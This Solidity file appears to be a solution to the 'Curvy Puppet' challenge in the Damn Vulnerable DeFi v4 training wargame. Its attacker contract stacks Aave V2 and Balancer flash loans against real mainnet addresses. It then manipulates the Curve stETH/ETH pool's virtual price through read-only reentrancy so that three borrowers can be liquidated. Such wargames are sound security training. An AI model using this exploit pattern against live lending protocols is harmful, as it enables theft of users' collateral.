// SPDX-License-Identifier: MIT
// Damn Vulnerable DeFi v4 (https://damnvulnerabledefi.xyz)
pragma solidity =0.8.25;

import {Test, console} from "forge-std/Test.sol";
import {IPermit2} from "permit2/interfaces/IPermit2.sol";
import {WETH} from "solmate/tokens/WETH.sol";
import {DamnValuableToken} from "../../src/DamnValuableToken.sol";
import {CurvyPuppetLending, IERC20} from "../../src/curvy-puppet/CurvyPuppetLending.sol";
import {CurvyPuppetOracle} from "../../src/curvy-puppet/CurvyPuppetOracle.sol";
import {IStableSwap} from "../../src/curvy-puppet/IStableSwap.sol";
import {IUniswapV3Pool} from "@uniswap/v3-core/contracts/interfaces/IUniswapV3Pool.sol";
import {IUniswapV2Pair} from "@uniswap/v2-core/contracts/interfaces/IUniswapV2Pair.sol";

////////////Interfaces////////////////
/////////////////////////////////////

// balancer-v2 flashloan recipient interface
interface IFlashLoanRecipient {
    function receiveFlashLoan(
        IERC20[] memory tokens,
        uint256[] memory amounts,
        uint256[] memory feeAmounts,
        bytes memory userData
    ) external;
}

// balancer-v2 vault interface
interface IVault {
    function flashLoan(
        IFlashLoanRecipient recipient,
        IERC20[] memory tokens,
        uint256[] memory amounts,
        bytes memory userData
    ) external;
}

/**
 * @title IFlashLoanReceiver interface
 * @notice Interface for the Aave fee IFlashLoanReceiver.
 * @author Aave
 * @dev implement this interface to develop a flashloan-compatible flashLoanReceiver contract
 *
 */
interface IFlashLoanReceiver {
    function executeOperation(
        address[] calldata assets,
        uint256[] calldata amounts,
        uint256[] calldata premiums,
        address initiator,
        bytes calldata params
    ) external returns (bool);
}

interface ILendingPool {
    function flashLoan(
        address receiverAddress,
        address[] calldata assets,
        uint256[] calldata amounts,
        uint256[] calldata modes,
        address onBehalfOf,
        bytes calldata params,
        uint16 referralCode
    ) external;
}

////////////Attacke Contract////////////////
////////////////////////////////////////////

contract CurvyPuppetAttacker is IFlashLoanRecipient, IFlashLoanReceiver {
    IPermit2 constant permit2 = IPermit2(0x000000000022D473030F116dDEE9F6B43aC78BA3);
    IStableSwap constant curvePool = IStableSwap(0xDC24316b9AE028F1497c275EB9192a3Ea0f67022);
    IERC20 constant stETH = IERC20(0xae7ab96520DE3A18E5e111B5EaAb095312D7fE84);
    WETH constant weth = WETH(payable(0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2));

    // IUniswapV3Pool constant V3_Pool_Wise_ETH = IUniswapV3Pool(0x21b8065d10f73EE2e260e5B47D3344d3Ced7596E);
    IVault constant balancer_vault = IVault(0xBA12222222228d8Ba445958a75a0704d566BF2C8);
    ILendingPool constant aaveV2Pool = ILendingPool(0x7d2768dE32b0b80b7a3454c06BdAc94A69DDc7A9);
    // where aSTETH is stored in aaveV2
    address aSTETH = 0x1982b2F5814301d4e9a8b0201555376e62F82428;

    uint256 constant TREASURY_WETH_BALANCE = 200e18;
    uint256 constant TREASURY_LP_BALANCE = 65e17;
    uint256 constant LENDER_INITIAL_LP_BALANCE = 1000e18;
    uint256 constant USER_INITIAL_COLLATERAL_BALANCE = 2500e18;
    uint256 constant USER_BORROW_AMOUNT = 1e18;
    uint256 constant ETHER_PRICE = 4000e18;
    uint256 constant DVT_PRICE = 10e18;

    DamnValuableToken dvt;
    CurvyPuppetLending lending;
    CurvyPuppetOracle oracle;

    address public user1;
    address public user2;
    address public user3;
    address public treasury;
    bool public isRemovingLiquidity;

    constructor(
        address _treasury,
        address _user1,
        address _user2,
        address _user3,
        DamnValuableToken _dvt,
        CurvyPuppetLending _lending,
        CurvyPuppetOracle _oracle
    ) payable {
        treasury = _treasury;
        user1 = _user1;
        user2 = _user2;
        user3 = _user3;
        dvt = _dvt;
        lending = _lending;
        oracle = _oracle;
        isRemovingLiquidity = false;

        // approve to permit2
        IERC20(lending.borrowAsset()).approve(address(permit2), type(uint256).max);
        permit2.approve({
            token: lending.borrowAsset(),
            spender: address(lending),
            amount: uint160(USER_BORROW_AMOUNT * 3),
            expiration: uint48(block.timestamp + 1 hours)
        });
    }

    function run() external {
        // get curvepool lp_token (borrowAsset) before
        uint256 LP_token_before = curvePool.get_virtual_price();
        // 1.09689044012956019
        console.log("LP_token_before:", LP_token_before);
        // ETH: 34543.279685479012272346
        console.log("Before Exchange ETH token 0 balance in pool:", curvePool.balances(0));
        // stETH: 35548.870433002420435140
        console.log("Before Exchange stETH token 1 balance in pool:", curvePool.balances(1));

        // uint256 collateralValue = getCollateralValue(collateralAmount) * 100; 2500*10*100
        // uint256 borrowValue = getBorrowValue(borrowAmount) * 175; 4000 *LP_Token_get_virtual_price * 175
        // 4000 *LP_Token_get_virtual_price * 175 >= 2500*10*100
        // LP_Token_get_virtual_price > 3.58 so the price of the LP token has to increase by 3.58 to liquidate
        // D/totalBalance >= 3.58, (Flashloan amount + 69 e21) / 69 e21 >= 3.58
        // flashloan amount >= 178 e21
        // 3.58 / 1.096 =3.26 The amount of stETH needs to be approximately 3.26 times the amount of ETH.

        // stETH AaveV2 Balance: 173,428 e18
        console.log("aavev2 stETH: :", IERC20(address(stETH)).balanceOf(aSTETH));
        // balancer flashloan ： 37，991 e18
        console.log("balancer weth:", IERC20(address(weth)).balanceOf(address(balancer_vault)));

        _flashloanOnAaveV2();
        _returnAsset();
    }

    // fllashloan more weth and stETH
    function _flashloanOnAaveV2() private {
        // flashloan borrow stETH from AaveV2
        address[] memory assets = new address[](2);
        assets[0] = address(stETH);
        assets[1] = address(weth);
        uint256 stETHBorrowAmount = IERC20(address(stETH)).balanceOf(aSTETH);
        // borrow 15000 ETH from Aave
        uint256 ethBorrowAmount = 15000e18;
        uint256[] memory amounts = new uint256[](2);
        amounts[0] = stETHBorrowAmount;
        amounts[1] = ethBorrowAmount;
        uint256[] memory modes = new uint256[](2);
        modes[0] = 0; // 0: flashloan
        modes[1] = 0;

        aaveV2Pool.flashLoan(address(this), assets, amounts, modes, address(this), "", 0);
    }

    // callback AAveV2 flashloan
    function executeOperation(
        address[] calldata assets,
        uint256[] calldata amounts,
        uint256[] calldata premiums,
        address initiator,
        bytes calldata params
    ) external returns (bool) {
        uint256 stEthBorrowedAave = amounts[0];
        uint256 ethBorrowedAave = amounts[1];
        uint256 feestETH = premiums[0];
        uint256 feeETH = premiums[1];
        // 173429.123014937400197065
        console.log("stEth Borrowed from Aave:", stEthBorrowedAave);
        // 156.086210713443660177
        console.log("fee stETH:", feestETH);
        // 15000.000000000000000000
        console.log("ETH borrowed from aave:", ethBorrowedAave);
        // 13.500000000000000000
        console.log("fee ETH:", feeETH);
        // countinue borrow ETH from balancer
        uint256 stETHTotalPayback = stEthBorrowedAave + feestETH;
        _flashloanOnBalancer(stETHTotalPayback);
        // approve the borrow amount with fee to AaveV2 lending Pool

        IERC20(address(stETH)).approve(address(aaveV2Pool), stETHTotalPayback);
        IERC20(address(weth)).approve(address(aaveV2Pool), ethBorrowedAave + feeETH);
        return true;
    }

    function _flashloanOnBalancer(uint256 stETHTotalPayback) private {
        // only borrow ETH from Balancer
        IERC20[] memory tokens = new IERC20[](1);
        tokens[0] = IERC20(address(weth));

        uint256 amount = IERC20(address(weth)).balanceOf(address(balancer_vault));
        uint256 amountsToBorrow = amount;
        uint256[] memory amounts = new uint256[](1);
        amounts[0] = amountsToBorrow;
        bytes memory userData = abi.encode(stETHTotalPayback);

        balancer_vault.flashLoan(this, tokens, amounts, userData);
    }

    // callback from Balancer
    function receiveFlashLoan(
        IERC20[] memory tokens,
        uint256[] memory amounts,
        uint256[] memory feeAmounts,
        bytes memory userData
    ) external {
        uint256 stETHTotalPayback = abi.decode(userData, (uint256));
        uint256 wethBorrowedFromBalancer = amounts[0];
        //37991.917252778937136234
        console.log("wethBorrowedFromBalancer:", wethBorrowedFromBalancer);
        uint256 WethBorrowedTotal = IERC20(address(weth)).balanceOf(address(this));
        weth.withdraw(WethBorrowedTotal);

        // 52991.917252778937136234
        console.log("WethBorrowedTotal:", WethBorrowedTotal);
        // Balancer flash Loan fee is 0
        uint256 fee = feeAmounts[0];
        console.log("Balancer fee:", fee);

        // // change some seth to eth
        // uint256 amout_stEthToEth = stEthBorrowedAmount * 20/100;
        // _exchangestETHToETH(amout_stEthToEth);

        uint256 ethToAdd = address(this).balance;
        uint256 stEthToAdd = IERC20(stETH).balanceOf(address(this));
        _attack(ethToAdd, stEthToAdd, stETHTotalPayback);

        // transfer the borrowed weth back to Balancer
        IERC20(address(weth)).transfer(msg.sender, wethBorrowedFromBalancer);
    }

    function _attack(uint256 amount0, uint256 amount1, uint256 stETHTotalPayback) private {
        _addLiquidity(amount0, amount1);
        // 206469.692509663775892840
        uint256 lP_Token_Got = IERC20(curvePool.lp_token()).balanceOf(address(this));
        // 206466.692509663775892840
        console.log("lP_Token_Got:", lP_Token_Got);

        // remove the token to manipulated LP price
        uint256 lP_Token_burn = IERC20(curvePool.lp_token()).balanceOf(address(this)) - 31e17;
        console.log("lP_Token_burn:", lP_Token_burn);
        (uint256 ETHReturned, uint256 stETHReturned) = _removeLiquidity(lP_Token_burn);

        _payFlashloan(stETHTotalPayback);
    }

    function _payFlashloan(uint256 stETHTotalPayback) private {
        // exchange the steth and pay flashloan
        uint256 stETH_balanceInPool = IERC20(address(stETH)).balanceOf(address(curvePool));
        uint256 ETH_balanceInPool = address(curvePool).balance;
        //49390.604332150000154344
        console.log("stETH balance left in curve pool:", stETH_balanceInPool);
        //20736.349228972717143671
        console.log("ETH balance left in curve pool:", ETH_balanceInPool);
        // The eth price ar emuch higer than stETH, can get more stETH back
        uint256 balancestETH = IERC20(address(stETH)).balanceOf(address(this));
        console.log("balance of stETH:", balancestETH);

        // change the eth to stETH to payback borrowed stETH
        uint256 stEthToExchange = stETHTotalPayback - balancestETH;
        // 13997.752748994968722550
        console.log("stETH amount To Exchange back to WETH:", stEthToExchange);

        uint256 testETHAmount = 13975e18;
        uint256 stETHOutput = curvePool.get_dy(0, 1, testETHAmount);
        console.log("test ETHAMount can change to stETH:", stETHOutput);

        _exchangeETHToStETH(testETHAmount);
        console.log("exchange success!");
        // pay borrowed WETH back
        uint256 ethBalanceLeft = address(this).balance;
        weth.deposit{value: ethBalanceLeft}();
        console.log("eth left at end:", ethBalanceLeft);
    }

    function _exchangeETHToStETH(uint256 amount) private {
        curvePool.exchange{value: amount}(0, 1, amount, 0);
    }

    function _exchangestETHToETH(uint256 amount) private {
        IERC20(address(stETH)).approve(address(curvePool), amount);
        curvePool.exchange(1, 0, amount, 0);
    }

    function _addLiquidity(uint256 amount0, uint256 amount1) private {
        // add borrowed stETH and EtH to curve Pool
        // approve stEth to CurvePool
        IERC20(address(stETH)).approve(address(curvePool), amount1);
        uint256[2] memory amounts;
        // coins0: ETH
        amounts[0] = amount0;
        // coins1: stETH
        amounts[1] = amount1;
        curvePool.add_liquidity{value: amount0}(amounts, 0);
    }

    function _removeLiquidity(uint256 amount) private returns (uint256 ETHReturned, uint256 stETHReturned) {
        // receive ETH to liquidate
        isRemovingLiquidity = true;
        uint256[2] memory amounts_returned;

        amounts_returned = curvePool.remove_liquidity(amount, [uint256(0), 0]);
        uint256 ETHReturned = amounts_returned[0];
        uint256 stETHReturned = amounts_returned[1];
        //  ETHReturned: 66998929949078182703603
        console.log("ETHReturned:", ETHReturned);
        // stETHReturned: 159587456476655875134694
        console.log("stETHReturned:", stETHReturned);
        isRemovingLiquidity = false;
    }

    receive() external payable {
        // only call liquidate after call _removeLiquidity
        if (isRemovingLiquidity) {
            // 3.577001378797454079
            uint256 manipulatedPrice = curvePool.get_virtual_price();
            console.log("Manipulated LP price:", manipulatedPrice);

            lending.liquidate(user1);
            lending.liquidate(user2);
            lending.liquidate(user3);
            console.log("liquidated");
        }
    }

    function _returnAsset() private {
        dvt.transfer(treasury, dvt.balanceOf(address(this)));
        IERC20(curvePool.lp_token()).transfer(treasury, IERC20(curvePool.lp_token()).balanceOf(address(this)));
        weth.deposit{value: address(this).balance}();
        weth.transfer(treasury, weth.balanceOf(address(this)));
    }
}
